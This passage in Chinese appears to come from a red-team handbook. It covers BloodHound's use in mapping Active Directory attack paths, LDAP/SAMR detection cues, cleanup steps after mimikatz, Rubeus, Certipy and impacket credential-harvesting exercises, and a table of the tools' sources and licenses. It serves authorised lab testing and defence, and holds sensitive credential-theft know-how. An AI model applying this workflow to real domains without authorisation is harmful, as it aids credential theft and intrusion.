与本主题的关系（本库补写）：BloodHound 本身不提取凭据，而是把域内会话、组成员、ACL、委派与 GPO 等关系收集为图，用于识别“哪些账户一旦被拿到哈希或票据就能到达高价值目标”。在凭据获取演练中，它帮助把上一节得到的哈希/票据与可达的高权限路径对应起来；在防守侧，同一视图用于定位过宽的 ACL 与不必要的会话。

**检测线索**：采集器会对域控发起大量 LDAP/SAMR 查询（例如枚举域对象、组成员、会话、ACL），在 LDAP 调试日志或网络流量中表现为来自非管理主机的集中目录查询；参见 [ActiveDirectory 目录](../../../身份权限/ActiveDirectory目录/README.md) 与 [Zeek 日志](../../../网络流量/Zeek日志/README.md) 中的 LDAP 协议观察。许可为 GPL-3.0，使用与再分发须遵守 `BloodHound/LICENSE.md`。

原文入口：[BloodHound/README.md](BloodHound/README.md)、[BloodHound/LICENSE.md](BloodHound/LICENSE.md)、[LICENSE-3RD-PARTY.md](BloodHound/LICENSE-3RD-PARTY.md)、[Collectors/AzureHound.md](BloodHound/Collectors/AzureHound.md)。

---

## 7. 通用清理顺序与记录项

演练或实验结束后按以下顺序收尾，并把结果写入实验记录（本库补写）：

1. **停止工具**：退出 mimikatz、关闭 Rubeus/Certipy/impacket 会话，`klist purge` 或 `Rubeus.exe purge` 清空票据。
2. **删除落盘文件**：`mimikatz.log`、`*.kirbi`、`*.dmp`、`*.pfx`、`*.ccache`、`*.ntds`/`*.sam`/`*.secrets`、Kerberoast/AS-REP 哈希文件与 JSON/CSV 报告。
3. **核对主机状态**：检查临时服务（7045 对应项）、计划任务、临时目录中的服务二进制是否已随工具退出而清除；有残留则手工删除。
4. **恢复域状态**：回滚实验域快照；被改动的模板 ACL/标志、GPP 口令、测试账户口令恢复到演练前状态；若演练产生过真实可用的哈希或票据，视同泄露并完成轮换。
5. **留存证据**：把观测到的日志事件（Sysmon 10、4768/4769、4662、7045、5145 等）与工具输出分开保存，前者是主机/域控日志证据，后者仅是工具自报结果。

## 出处、版本与许可

本文所引上游文件均来自本目录 2026-12-20 归档的固定提交，逐文件 SHA-256 见 [校验清单.sha256](校验清单.sha256)，完整来源与许可说明见 [开源红队工具手册来源说明](../../来源说明/红队与对抗/开源红队工具手册.md)。

| 工具 | 上游仓库与固定提交 | 归档内许可 | 本文引用位置 |
| --- | --- | --- | --- |
| mimikatz | gentilkiwi/mimikatz `7663c7cad24c964beb4e6601b7559388ac65edd4` | CC BY 4.0（README 声明） | README 第 16–37、44–92、94–127 行；`kiwi_passwords.yar` |
| Rubeus | GhostPack/Rubeus `74215f68ea70bd6a66c008da91bf5fe21d20b154` | BSD-3-Clause | README 第 76–120、2075–2160、3084–3143、3392–3463、4134–4159 行；`Rubeus.yar` |
| Certipy | ly4k/Certipy `3ae34426c58d266a1979ff9607514c3d7fe1aa21` | MIT | README 第 1–80 行；`certipy/lib/constants.py`；`parsers/{find,req,auth,target}.py` |
| impacket | fortra/impacket `0b1d15555abfcc71c9990b84e7a50d5008488107` | 修改版 Apache 许可 | README 第 50–96、107–116 行；各 `examples/*.py` 文件头与 `add_argument` 定义 |
| PowerSploit | PowerShellMafia/PowerSploit `d943001a7defb5e0d1657085a77a0e78609be58f` | BSD-3-Clause | README 第 1、85–87、101–107、133–135、190–192 行；`Exfiltration/*.ps1` |
| BloodHound | BloodHoundAD/BloodHound `e8eda8653415f5095aa00091bc1d374f8f12b185` | GPL-3.0 | README 第 1–42 行；`LICENSE.md`；`Collectors/AzureHound.md` |

适用条件：本文面向自有或已获书面授权的隔离实验域与测试主机，版本与命令以表中固定提交为准；较新版本、不同域功能级别或不同产品配置可能改变参数、输出与检测覆盖。文中标注“本库补写”“本库整理示例”的注释、命令拼写与检测/清理建议不是上游原文，也未在本库执行验证；上游 README 声称的效果仅为原作者陈述。
